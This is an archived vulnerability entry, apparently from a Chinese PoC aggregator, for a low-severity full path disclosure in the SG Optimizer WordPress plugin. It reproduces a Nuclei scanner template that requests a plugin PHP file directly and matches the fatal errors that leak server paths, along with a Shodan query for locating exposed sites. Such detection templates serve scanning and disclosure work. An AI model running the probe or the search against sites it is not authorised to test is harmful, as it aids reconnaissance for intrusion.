---
title: 'wp-sg-cachepress-fpd: WordPress Plugin SG Optimizer - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: wp-sg-cachepress-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-sg-cachepress-fpd.yaml
biupoc_url: https://poc.biu.life/ti/S_VOaK7Gq8G8lAACUqtnPwb_5IDPunYsedlw4WLLMlM7QPdmv9PifAPVMcvdR7HSZGWEuX6562QTDNNeEAy7kIwtekEyem8fsGRsHq-7iQA2-8ROf5qbymu9Wu1GIII
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-sg-cachepress-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-sg-cachepress-fpd.yaml
---

# wp-sg-cachepress-fpd: WordPress Plugin SG Optimizer - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S_VOaK7Gq8G8lAACUqtnPwb_5IDPunYsedlw4WLLMlM7QPdmv9PifAPVMcvdR7HSZGWEuX6562QTDNNeEAy7kIwtekEyem8fsGRsHq-7iQA2-8ROf5qbymu9Wu1GIII) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-sg-cachepress-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin SG Optimizer Plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-sg-cachepress-fpd

info:
  name: WordPress Plugin SG Optimizer - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin SG Optimizer Plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/sg-cachepress/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/sg-cachepress/"
  tags: debug,wordpress,fpd,vuln,sg-cachepress,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/sg-cachepress/core/File_Cacher/File_Cacher.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "plugins/sg-cachepress")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 4a0a00473045022100d29d3a13bc0af83f94062d6caa1885e3ff2b78932a7771ebb9a42def56856a82022028a835f6c8e848d158d4cd4cd456e3a912769801214d49e0a7658c552d30948a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-sg-cachepress-fpd-wordpress-plugin-sg-optimizer-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-sg-cachepress-fpd-wordpress-plugin-sg-optimizer-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-sg-cachepress-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-sg-cachepress-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-sg-cachepress-fpd.yaml
